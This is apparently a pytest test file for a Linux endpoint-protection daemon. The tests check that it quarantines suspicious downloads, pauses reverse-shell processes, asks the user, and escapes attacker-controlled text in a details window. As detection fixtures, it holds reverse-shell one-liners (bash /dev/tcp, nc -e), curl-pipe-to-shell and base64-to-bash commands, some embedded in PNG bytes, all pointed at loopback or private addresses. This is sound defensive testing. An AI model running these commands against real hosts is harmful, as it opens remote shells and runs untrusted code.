"""The simple product experience: on/off, hold-then-ask for files, pause-then-ask for
critical programs, ask-only for the rest, and a details window with the decisions."""

from __future__ import annotations

import os
import signal
import subprocess
import time
from pathlib import Path
from urllib.parse import unquote

import pytest

from aegisx_api.operator.scan import scan_bytes
from aegisx_api.protect import cli as protect_cli
from aegisx_api.protect import dialogs
from aegisx_api.protect.config import ProtectConfig, load_config
from aegisx_api.protect.daemon import FrozenStore, Guardian, PopupAnswer, Popups, read_events
from aegisx_api.protect.explain import explain, file_details, process_details
from aegisx_api.protect.procscan import Finding, ProcessVerdict, read_proc
from aegisx_api.protect.quarantine import Quarantine

REVERSE_SHELL = "bash -i >& /dev/tcp/127.0.0.1/9 0>&1"
PNG = (b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x06\x00\x00"
       b"\x00\x1f\x15\xc4\x89\x00\x00\x00\x00IEND\xaeB`\x82")


@pytest.fixture(autouse=True)
def isolated_home(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    for name in ("XDG_CONFIG_HOME", "XDG_STATE_HOME", "XDG_DATA_HOME"):
        monkeypatch.setenv(name, str(tmp_path / name.lower()))
    return tmp_path


class SilentPopups(Popups):
    def __init__(self) -> None:
        super().__init__(enabled=False)
        self.shown: list[tuple[str, str, dict[str, str], dict[str, object]]] = []

    def show(self, title, body, *, urgency="critical", actions=None, context=None):  # type: ignore[no-untyped-def,override]
        self.shown.append((title, body, actions or {}, context or {}))
        return False


def _guardian(tmp_path: Path, **overrides: object) -> Guardian:
    (tmp_path / "dl").mkdir(exist_ok=True)
    (tmp_path / "tmpdir").mkdir(exist_ok=True)
    config = ProtectConfig(watch_dirs=[str(tmp_path / "dl")], temp_dirs=[str(tmp_path / "tmpdir")],
                           **overrides)  # type: ignore[arg-type]
    return Guardian(config.validate(), popups=SilentPopups(), verbose=False)


def _last(guardian: Guardian) -> tuple[str, str, dict[str, str], dict[str, object]]:
    return guardian.popups.shown[-1]  # type: ignore[attr-defined,no-any-return]


def _spawn(command: str) -> subprocess.Popen[bytes]:
    return subprocess.Popen(  # noqa: S603
        ["/bin/bash", "-c", f"{command} & sleep 30 & wait"],
        stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True,
    )


def _state(pid: int, want: tuple[str, ...] = (), timeout: float = 3.0) -> str:
    deadline = time.monotonic() + timeout
    while True:
        try:
            with open(f"/proc/{pid}/stat") as handle:
                state = handle.read().rpartition(")")[2].split()[0]
        except FileNotFoundError:
            return "gone"
        if not want or state in want or time.monotonic() > deadline:
            return state
        time.sleep(0.02)


# ---------------- defaults: "just turn it on" ----------------
def test_default_is_pause_critical_and_hold_files() -> None:
    config = load_config()
    assert config.mode == "freeze" and config.download_action == "quarantine"
    assert config.notify_threshold == 60 and config.freeze_threshold == 90


# ---------------- files: hold first, then ask ----------------
def test_unusual_download_is_held_and_user_deletes_it_to_trash(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    evil = tmp_path / "dl" / "hinh nen.png"
    evil.write_bytes(PNG + f"\n{REVERSE_SHELL}\n".encode())
    guardian.handle_file(str(evil))
    assert not evil.exists()  # held at once, before anyone can open it
    title, body, actions, ctx = _last(guardian)
    assert "tạm giữ" in title and "hinh nen.png" in body
    assert {"keep", "delete", "details"} <= set(actions)
    assert "reverse shell" in str(ctx["details"]) and "Giữ lại" in str(ctx["details"])
    guardian.handle_answer(PopupAnswer("delete", ctx))
    trash = tmp_path / "xdg_data_home" / "Trash"
    assert (trash / "files" / "hinh nen.png").exists()
    info = (trash / "info" / "hinh nen.png.trashinfo").read_text()
    assert unquote(info.split("Path=")[1].splitlines()[0]) == str(evil)
    assert Quarantine().entries() == []
    assert [e["kind"] for e in read_events()][-1] == "file_trashed"


def test_closing_the_question_keeps_the_file_held(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    evil = tmp_path / "dl" / "x.png"
    evil.write_bytes(PNG + REVERSE_SHELL.encode())
    guardian.handle_file(str(evil))
    guardian.handle_answer(PopupAnswer("later", _last(guardian)[3]))
    assert not evil.exists() and len(Quarantine().entries()) == 1


def test_medium_download_asks_but_temp_folder_only_logs(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    script = "#!/bin/sh\ncurl -fsSL http://127.0.0.1:9/x | sh\n"  # DOWNLOAD_PIPE_SHELL = 75
    in_downloads = tmp_path / "dl" / "install.sh"
    in_downloads.write_text(script)
    guardian.handle_file(str(in_downloads))
    assert not in_downloads.exists()  # >= 60 in a download folder: held and asked
    shown = len(guardian.popups.shown)  # type: ignore[attr-defined]
    in_temp = tmp_path / "tmpdir" / "build.sh"
    in_temp.write_text(script)
    guardian.handle_file(str(in_temp))
    assert in_temp.exists()  # 75 < 80 in a temp folder: logged, not touched, no popup
    assert len(guardian.popups.shown) == shown  # type: ignore[attr-defined]
    assert read_events()[-1]["response"] == "logged"
    critical = tmp_path / "tmpdir" / "x.png"
    critical.write_bytes(PNG + REVERSE_SHELL.encode())
    guardian.handle_file(str(critical))
    assert not critical.exists()  # critical in a temp folder is still held


def test_low_signal_files_never_interrupt(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    pdf = tmp_path / "dl" / "invoice.pdf"
    pdf.write_bytes(b"%PDF-1.4\n1 0 obj << /URI (https://example.invalid) >> endobj\n%%EOF")
    guardian.handle_file(str(pdf))
    assert pdf.exists() and guardian.popups.shown == []  # type: ignore[attr-defined]


# ---------------- processes ----------------
def test_critical_program_is_paused_then_user_ends_it_from_details(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    asked: list[tuple[str, list[str]]] = []

    def fake_dialog(title: str, markup: str, choices: list[dialogs.Choice]) -> str:
        asked.append((markup, [c.key for c in choices]))
        return "kill"

    guardian.asker = fake_dialog
    proc = _spawn(REVERSE_SHELL)
    try:
        time.sleep(0.2)
        info = read_proc(proc.pid)
        assert info is not None
        guardian.handle_process(guardian.inspector.inspect(info), origin="test")
        assert _state(proc.pid, ("T",)) == "T"  # paused BEFORE asking
        title, body, _actions, ctx = _last(guardian)
        assert "tạm dừng" in title and f"pid {proc.pid}" in body
        guardian.handle_answer(PopupAnswer("details", ctx))  # user clicks the notification
        answer = guardian.popups.answers.get(timeout=5)
        assert asked and asked[0][1] == ["kill", "release", "later"]
        assert "TẠM DỪNG" in asked[0][0] and "Dòng lệnh" in asked[0][0]
        guardian.handle_answer(answer)
        proc.wait(timeout=5)
        assert proc.returncode == -signal.SIGKILL
        assert FrozenStore().live() == {}
    finally:
        if proc.poll() is None:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait()


def test_suspicious_but_not_critical_program_is_only_asked(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    proc = _spawn("echo x | base64 -d | bash")  # DECODE_PIPE_SHELL = 70 → ask, never auto
    try:
        time.sleep(0.2)
        info = read_proc(proc.pid)
        assert info is not None
        verdict = guardian.inspector.inspect(info)
        assert 60 <= verdict.runtime_score < 90
        guardian.handle_process(verdict, origin="test")
        assert _state(proc.pid) in ("S", "R")  # not paused on its own
        _t, _b, actions, ctx = _last(guardian)
        assert {"freeze", "kill", "details"} <= set(actions)
        guardian.handle_answer(PopupAnswer("kill", ctx))
        proc.wait(timeout=5)
        assert [e["kind"] for e in read_events()][-1] == "killed_by_user"
    finally:
        if proc.poll() is None:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait()


def test_programs_aegisx_cannot_control_get_details_only(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    other_uid = 0 if os.geteuid() != 0 else 65534
    init = read_proc(1)  # a live process AegisX may not touch
    assert init is not None
    verdict = ProcessVerdict(pid=1, ppid=0, uid=other_uid, start_ticks=init.start_ticks,
                             exe="/usr/bin/x",
                             argv=["bash", "-c", REVERSE_SHELL],
                             findings=[Finding("BASH_SOCKET_SHELL_V1", 90, "behavior", "")])
    guardian.handle_process(verdict, origin="test")
    _t, _b, actions, ctx = _last(guardian)
    assert ctx["kind"] == "process-info"
    assert not {"freeze", "kill", "release"} & set(actions)


def test_dialog_missing_falls_back_to_browser_and_brings_buttons_back(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    guardian = _guardian(tmp_path)
    evil = tmp_path / "dl" / "x.png"
    evil.write_bytes(PNG + REVERSE_SHELL.encode())
    guardian.handle_file(str(evil))
    monkeypatch.setattr(dialogs, "available_backend", lambda: None)
    guardian.asker = lambda title, markup, choices: None
    guardian.handle_answer(PopupAnswer("details", _last(guardian)[3]))
    guardian.handle_answer(guardian.popups.answers.get(timeout=5))  # "reshow"
    _t, _b, actions, _ctx = _last(guardian)
    assert {"keep", "delete"} <= set(actions) and "details" not in actions


def test_open_decisions_are_asked_again_after_restart(tmp_path: Path) -> None:
    first = _guardian(tmp_path)
    evil = tmp_path / "dl" / "x.png"
    evil.write_bytes(PNG + REVERSE_SHELL.encode())
    first.handle_file(str(evil))
    proc = _spawn(REVERSE_SHELL)
    try:
        time.sleep(0.2)
        info = read_proc(proc.pid)
        assert info is not None
        first.handle_process(first.inspector.inspect(info), origin="test")
        assert _state(proc.pid, ("T",)) == "T"
        second = _guardian(tmp_path)  # e.g. after logging in again
        assert second.reraise_pending() == 2
        kinds = {ctx["kind"] for _t, _b, _a, ctx in second.popups.shown}  # type: ignore[attr-defined]
        assert kinds == {"frozen", "held"}
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()


# ---------------- plain-language details ----------------
def test_details_escape_attacker_controlled_text() -> None:
    verdict = ProcessVerdict(pid=4242, ppid=1, uid=os.geteuid(), start_ticks=1,
                             exe="/opt/<img src=x>", argv=["<b>bash</b>", "-c", "x" * 400],
                             findings=[Finding("PROC_EXEC_FROM_TEMP", 70, "trait", "<script>")])
    page = process_details(verdict, frozen=False)
    assert "<img" not in page and "<script>" not in page and "&lt;img" in page
    assert "x" * 100 not in page  # long command wrapped so the window stays readable
    report = scan_bytes(PNG + REVERSE_SHELL.encode(), "/d/<i>a.png")
    assert "<i>a.png" not in file_details(report, "/d/<i>a.png", held=True)


def test_every_rule_the_product_can_raise_has_an_explanation() -> None:
    from aegisx_api.detection.rules.command_line import _RULES

    for rule in _RULES:
        assert not explain(rule.rule_id).startswith("Khớp luật"), rule.rule_id
    for rule_id in ("PROC_FILELESS_MEMFD", "IMAGE_TRAILING_DATA", "OFFICE_MACRO", "PDF/Launch"):
        assert not explain(rule_id).startswith("Khớp luật")
    assert explain("CODE:BASH_SOCKET_SHELL_V1").startswith("Trong file chương trình")


# ---------------- dialogs ----------------
def _fake_tool(tmp_path: Path, name: str, script: str) -> Path:
    tool = tmp_path / "bin" / name
    tool.parent.mkdir(exist_ok=True)
    tool.write_text("#!/bin/sh\n" + script)
    tool.chmod(0o755)
    return tool


def test_kdialog_buttons_map_to_decisions(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    choices = [dialogs.Choice("kill", "Kết thúc"), dialogs.Choice("release", "Thả ra"),
               dialogs.Choice("later", "Để sau")]
    for code, expected in ((0, "kill"), (1, "release"), (2, None)):
        _fake_tool(tmp_path, "kdialog", f"exit {code}\n")
        monkeypatch.setenv("PATH", str(tmp_path / "bin"))
        assert dialogs.ask("t", "<html>x</html>", choices) == expected


def test_zenity_extra_button(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_tool(tmp_path, "zenity", "echo 'Thả ra'\nexit 1\n")
    monkeypatch.setenv("PATH", str(tmp_path / "bin"))
    choices = [dialogs.Choice("kill", "Kết thúc"), dialogs.Choice("release", "Thả ra"),
               dialogs.Choice("later", "Để sau")]
    assert dialogs.ask("t", "<html><b>x</b><br>y</html>", choices) == "release"


# ---------------- on / off ----------------
def test_on_off_install_service_menu_entry_and_config(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    calls: list[tuple[str, ...]] = []
    monkeypatch.setattr(protect_cli, "_systemctl", lambda *a: calls.append(a) or 0)
    monkeypatch.setattr(protect_cli, "_toast", lambda *a: None)
    assert protect_cli.main(["on"]) == 0
    assert ("enable", protect_cli.UNIT_NAME) in calls
    assert ("restart", protect_cli.UNIT_NAME) in calls  # an update takes effect at once
    assert protect_cli._user_unit_path().exists()
    desktop = protect_cli._desktop_path().read_text()
    assert "Bật/Tắt" in desktop and "aegisx_api.protect.cli toggle" in desktop
    assert load_config().mode == "freeze"
    assert protect_cli.main(["off"]) == 0
    assert ("disable", "--now", protect_cli.UNIT_NAME) in calls
    assert protect_cli._user_unit_path().exists()  # kept: disable is what removes it from login
    assert protect_cli._desktop_path().exists()  # stays, so it can be turned back on


def test_toggle_follows_service_state(monkeypatch: pytest.MonkeyPatch) -> None:
    seen: list[str] = []
    monkeypatch.setattr(protect_cli, "cmd_on", lambda a: seen.append("on") or 0)
    monkeypatch.setattr(protect_cli, "cmd_off", lambda a: seen.append("off") or 0)
    monkeypatch.setattr(protect_cli, "_service_state", lambda: "active")
    protect_cli.main(["toggle"])
    monkeypatch.setattr(protect_cli, "_service_state", lambda: "inactive")
    protect_cli.main(["toggle"])
    assert seen == ["off", "on"]


def test_unit_file_is_valid_for_systemd(tmp_path: Path) -> None:
    import shutil

    analyze = shutil.which("systemd-analyze")
    if analyze is None:
        pytest.skip("systemd-analyze not available")
    if not Path(os.environ.get("XDG_RUNTIME_DIR", "/nonexistent"), "systemd").is_dir():
        pytest.skip("no systemd user session to verify against")
    unit = tmp_path / protect_cli.UNIT_NAME
    unit.write_text(protect_cli._unit_text())
    result = subprocess.run([analyze, "--user", "verify", str(unit)],  # noqa: S603
                            capture_output=True, text=True, check=False)
    assert result.returncode == 0, result.stderr


def test_open_dialogs_are_withdrawn_on_stop(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    import threading

    marker = tmp_path / "closed"
    _fake_tool(tmp_path, "kdialog", f"trap '/usr/bin/touch {marker}; exit 2' TERM\n"
                                    "while :; do /usr/bin/sleep 0.05; done\n")
    monkeypatch.setenv("PATH", str(tmp_path / "bin"))
    choices = [dialogs.Choice("a", "A"), dialogs.Choice("b", "B"), dialogs.Choice("c", "C")]
    result: list[str | None] = []
    worker = threading.Thread(target=lambda: result.append(dialogs.ask("t", "x", choices)))
    worker.start()
    deadline = time.monotonic() + 5
    while not dialogs._open and time.monotonic() < deadline:
        time.sleep(0.02)
    assert dialogs.close_all() == 1
    worker.join(timeout=5)
    assert marker.exists() and result == [None]  # withdrawn = "decide later"


def test_double_click_on_the_menu_entry_is_off_then_on(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Two toggles at once must serialize: the second sees the result of the first."""
    import threading

    state = {"active": True}
    order: list[str] = []
    monkeypatch.setattr(protect_cli, "_toast", lambda *a: None)
    monkeypatch.setattr(protect_cli, "_service_state",
                        lambda: "active" if state["active"] else "inactive")

    def fake_systemctl(*args: str) -> int:
        if args[:2] == ("disable", "--now"):
            time.sleep(0.3)  # stopping takes a moment: the second click arrives meanwhile
            state["active"] = False
            order.append("off")
        if args[:1] == ("restart",):
            state["active"] = True
            order.append("on")
        return 0

    monkeypatch.setattr(protect_cli, "_systemctl", fake_systemctl)
    clicks = [threading.Thread(target=protect_cli.main, args=(["toggle"],)) for _ in range(2)]
    for click in clicks:
        click.start()
        time.sleep(0.05)
    for click in clicks:
        click.join(timeout=10)
    assert order == ["off", "on"] and state["active"]


# ---------------- reverse shells, however they are wrapped ----------------
@pytest.mark.parametrize("payload", [
    "while :; do bash -i >& /dev/tcp/127.0.0.1/4444 0>&1; sleep 1; done",
    "for i in 1 2; do nc 10.0.0.1 4444 -e /bin/sh; done",
    "if true; then bash -i >& /dev/tcp/10.0.0.1/9 0>&1; fi",
])
def test_reverse_shell_wrapped_in_shell_syntax_is_runtime_evidence(payload: str) -> None:
    from aegisx_api.detection.defaults import create_default_engine
    from aegisx_api.protect.procscan import ProcessInspector, ProcInfo

    inspector = ProcessInspector(create_default_engine())
    info = ProcInfo(1, 1, 1000, 1, "/usr/bin/bash", ["bash", "-c", payload], "/")
    verdict = inspector.inspect(info)
    assert verdict.runtime_score >= 90  # auto-pause, not just "ask"


def test_benign_shell_loop_stays_quiet() -> None:
    from aegisx_api.detection.defaults import create_default_engine
    from aegisx_api.protect.procscan import ProcessInspector, ProcInfo

    inspector = ProcessInspector(create_default_engine())
    argv = ["bash", "-c", "while :; do echo hi; sleep 1; done"]
    assert inspector.inspect(ProcInfo(1, 1, 1000, 1, "/usr/bin/bash", argv, "/")).findings == []


def test_shell_driven_over_a_network_socket_is_caught_whatever_its_command_line() -> None:
    """The evidence is that its stdin/stdout are a TCP connection. It rewires itself
    without starting a new shell, which the kernel exec guard (if installed) cannot see."""
    import socket

    from aegisx_api.protect.procscan import read_proc, stdio_socket_findings

    server = socket.create_server(("127.0.0.1", 0))
    port = server.getsockname()[1]
    proc = subprocess.Popen(  # noqa: S603 - connects only to our own loopback listener
        ["/bin/bash", "-c", f"exec 0<>/dev/tcp/127.0.0.1/{port} 1>&0; sleep 5; :"],
        stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        start_new_session=True,
    )
    try:
        conn, _ = server.accept()
        deadline = time.monotonic() + 5
        found: list[object] = []
        while not found and time.monotonic() < deadline:
            info = read_proc(proc.pid)
            found = stdio_socket_findings(info) if info else []
            time.sleep(0.05)
        assert found and found[0].rule_id == "PROC_SHELL_STDIO_SOCKET"  # type: ignore[attr-defined]
        conn.close()
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()
        server.close()


def test_terminal_and_pipe_shells_are_not_network_shells() -> None:
    from aegisx_api.protect.procscan import read_proc, stdio_socket_findings

    proc = subprocess.Popen(["/bin/bash", "-c", "sleep 5"], stdin=subprocess.PIPE,
                            stdout=subprocess.PIPE, start_new_session=True)
    try:
        time.sleep(0.2)
        info = read_proc(proc.pid)
        assert info is not None and stdio_socket_findings(info) == []
    finally:
        proc.kill()
        proc.wait()


def test_question_about_an_exited_program_is_withdrawn(tmp_path: Path) -> None:
    marker = tmp_path / "withdrawn"
    fake = _fake_tool(tmp_path, "notify-send",
                      f"trap '/usr/bin/touch {marker}; exit 0' INT\necho 5\n"
                      "while :; do /usr/bin/sleep 0.05; done\n")
    popups = Popups(enabled=False)
    popups.notify_send = str(fake)
    gone = {"kind": "frozen", "pid": 999999, "start_ticks": 1}
    alive = {"kind": "held", "id": "x"}
    popups.show("t", "b", actions={"kill": "x"}, context=gone)
    deadline = time.monotonic() + 5
    while not popups.open and time.monotonic() < deadline:
        time.sleep(0.02)
    assert popups.withdraw_where(lambda ctx: False) == 0
    assert popups.withdraw_where(Guardian._process_gone) == 1
    deadline = time.monotonic() + 5
    while not marker.exists() and time.monotonic() < deadline:
        time.sleep(0.02)
    assert marker.exists() and not Guardian._process_gone(alive)


def test_running_the_same_script_again_alerts_again_but_its_forks_do_not(tmp_path: Path) -> None:
    guardian = _guardian(tmp_path)
    script = tmp_path / "rs.sh"
    # `false &&` : the scanner sees the reverse shell, the shell never runs it.
    script.write_text(f"#!/bin/bash\nfalse && {REVERSE_SHELL}\n( sleep 30 ) &\nsleep 30\n")
    runs = []
    try:
        for _ in range(2):  # the user runs the same file twice
            proc = subprocess.Popen(["/bin/bash", str(script)],  # noqa: S603
                                    stdin=subprocess.DEVNULL, start_new_session=True)
            runs.append(proc)
            time.sleep(0.3)
            from aegisx_api.protect.procscan import list_pids

            for pid in list_pids():  # the run itself and its `( … )` subshell fork
                info = read_proc(pid)
                if info and info.argv == ["/bin/bash", str(script)]:
                    guardian.handle_process(guardian.inspector.inspect(info), origin="test")
        asked = [ctx for _t, _b, _a, ctx in guardian.popups.shown]  # type: ignore[attr-defined]
        assert len(asked) == 2  # one alert per run, none for the forks
        assert {ctx["pid"] for ctx in asked} == {p.pid for p in runs}
    finally:
        for proc in runs:
            os.killpg(proc.pid, signal.SIGKILL)
            proc.wait()


def test_paused_question_is_withdrawn_once_released_elsewhere(tmp_path: Path) -> None:
    """`aegisx thaw PID` from a terminal: the Thả ra/Kết thúc popup is now moot."""
    guardian = _guardian(tmp_path)
    proc = _spawn(REVERSE_SHELL)
    try:
        time.sleep(0.2)
        info = read_proc(proc.pid)
        assert info is not None
        guardian.handle_process(guardian.inspector.inspect(info), origin="test")
        assert _state(proc.pid, ("T",)) == "T"
        from aegisx_api.protect.daemon import thaw_process

        assert thaw_process(proc.pid) == "released"
        assert proc.pid not in FrozenStore().live()
    finally:
        os.killpg(proc.pid, signal.SIGKILL)
        proc.wait()
